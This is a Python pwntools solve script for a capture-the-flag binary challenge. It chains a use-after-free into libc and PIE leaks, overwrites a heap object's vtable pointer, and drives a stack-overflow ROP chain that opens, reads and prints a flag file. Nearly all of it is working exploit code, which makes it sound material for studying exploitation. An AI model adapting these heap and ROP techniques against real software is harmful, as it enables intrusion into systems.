#!/usr/bin/env python3
from pwn import *
import sys
# Cre: vilex1337
# abyssal-descent : UAF (stale realtime_feed after realloc-move) -> libc/PIE leaks
#   + overlap pressure object on dangling ping-array -> overwrite pressure vtable ptr
#   -> reach dead hw_cal_v1() (64-byte stack buffer overflow, no canary) in the diagnostic thread
#   -> ORW ROP (seccomp blocks execve/fork).

# python3 solve.py              run against ./chall_patched, reads ./flag.txt
# python3 solve.py HOST PORT    run against a remote copy, reads /flag

REMOTE = len(sys.argv) == 3
FLAG_PATH = b"/flag" if REMOTE else b"flag.txt"

context.binary = exe = ELF("./chall_patched", checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

p = conn()

def sel(o):
    p.recvuntil(b'0. Emergency surface\n', timeout=8); p.sendline(str(o).encode())
def init_sonar(n):
    sel(1); p.sendlineafter(b'channels: ', str(n).encode()); p.recvuntil(b'online.\n', timeout=8)
def record(data):
    sel(2); p.sendlineafter(b'length: ', str(len(data)).encode())
    p.sendafter(b'Ping data: ', data); p.recvuntil(b'recorded', timeout=8)
def enable():
    sel(3); p.recvuntil(b'enabled.\n', timeout=8)
def query(idx):
    sel(4); p.sendlineafter(b'Index: ', str(idx).encode())
    return int(p.recvline(timeout=8).split(b'= ')[1], 16)
def correct(idx, val):
    sel(5); p.sendlineafter(b'Index: ', str(idx).encode())
    p.sendafter(b'8 raw bytes): ', p64(val)); p.recvuntil(b'corrected', timeout=8)
def init_pressure(idn):
    sel(6); p.sendlineafter(b'Sensor ID: ', str(idn).encode()); p.recvuntil(b'online', timeout=8)
def run_diag(data):
    sel(7); p.sendlineafter(b'length: ', str(len(data)).encode())
    p.sendafter(b'Diagnostic data: ', data)

def main():
    # ---------- Phase A: libc leak ----------
    # cap=next_pow2(200)=256 -> ping array = 0x800 (unsorted-sized). Fill to cap, enable
    # (caches realtime_feed=array), then one more record reallocs+frees the old array
    # into the unsorted bin. That ping's own malloc takes the first 0x20 bytes of it, so
    # the fd of what is left (main_arena+96) is at index 4 of the stale array.
    init_sonar(200)
    for i in range(256):
        record(b'P%03d' % i)
    enable()
    record(b'GROW')
    libc_leak = query(4)
    libc.address = libc_leak - 0x203b20
    log.info("libc leak  = %#x", libc_leak)
    log.info("libc base  = %#x", libc.address)
    assert libc.address & 0xfff == 0, "libc base not aligned"

    # ---------- Phase B: PIE leak + overwrite *pressure ----------
    # Fresh small sonar: cap=8 -> 0x50 chunks. Fill, enable (cache A1), grow (A1->tcache[0x50]),
    # consume the freed sizes chunk so A1 becomes tcache head, then init_pressure() gets
    # A1 as the pressure object -> pressure overlaps the dangling realtime_feed.
    init_sonar(5)
    for i in range(8):
        record(b'Q%03d' % i)
    enable()
    record(b'GROW')          # A1 (old ping array), then S1 (old sizes) -> tcache[0x50]
    record(b'C' * 0x48)      # consume S1 -> tcache[0x50] head = A1
    init_pressure(0x1337)    # malloc(0x40) -> A1 ; pressure now overlaps realtime_feed

    pie = query(0) - 0x4d20  # slot0 == pressure->vtable == pie + 0x4d20
    exe.address = pie
    log.info("pie base   = %#x", pie)
    assert pie & 0xfff == 0, "pie base not aligned"

    buf1 = pie + 0x6080      # global diagnostic buffer (rsi into hw_cal_v1), 0x400 bytes
    buf2 = pie + 0x5880      # unused half of the global ping buffer, read target for the flag
    hw_cal_v1 = pie + 0x1971
    pop_rdi = pie + 0x1613
    pop_rsi = pie + 0x161c
    pop_rdx = pie + 0x1621
    ret     = pie + 0x1618

    # Point pressure's vtable pointer at buf1. calibrate_thread calls *(*pressure + 0x10)
    # = *(buf1 + 0x10); we place &hw_cal_v1 there in the diagnostic payload itself.
    correct(0, buf1)

    # ---------- build ORW ROP executed in hw_cal_v1's frame (thread stack) ----------
    path_off = 0x200
    path_addr = buf1 + path_off
    rop  = b''
    rop += p64(ret)
    rop += p64(pop_rdi) + p64(path_addr) + p64(pop_rsi) + p64(0)
    rop += p64(pop_rdx) + p64(0) + p64(libc.sym['open'])
    rop += p64(pop_rdi) + p64(3) + p64(pop_rsi) + p64(buf2)
    rop += p64(pop_rdx) + p64(0x100) + p64(libc.sym['read'])
    rop += p64(pop_rdi) + p64(1) + p64(pop_rsi) + p64(buf2)
    rop += p64(pop_rdx) + p64(0x100) + p64(libc.sym['write'])

    payload  = b'A' * 0x10
    payload += p64(hw_cal_v1)          # buf1+0x10 -> fake vtable[0x10]
    payload += b'A' * (0x40 - 0x18)    # pad to saved rbp
    payload += p64(buf1)               # saved rbp (writable)
    payload += rop
    assert len(payload) <= path_off, "rop overruns path"
    payload = payload.ljust(path_off, b'\x00') + FLAG_PATH + b'\x00'
    assert len(payload) <= 0x400, "payload too long for buf_1"

    run_diag(payload)

    data = p.recvall(timeout=6)
    print(data.split(b'\x00')[0].decode(errors='replace'))

if __name__ == '__main__':
    main()
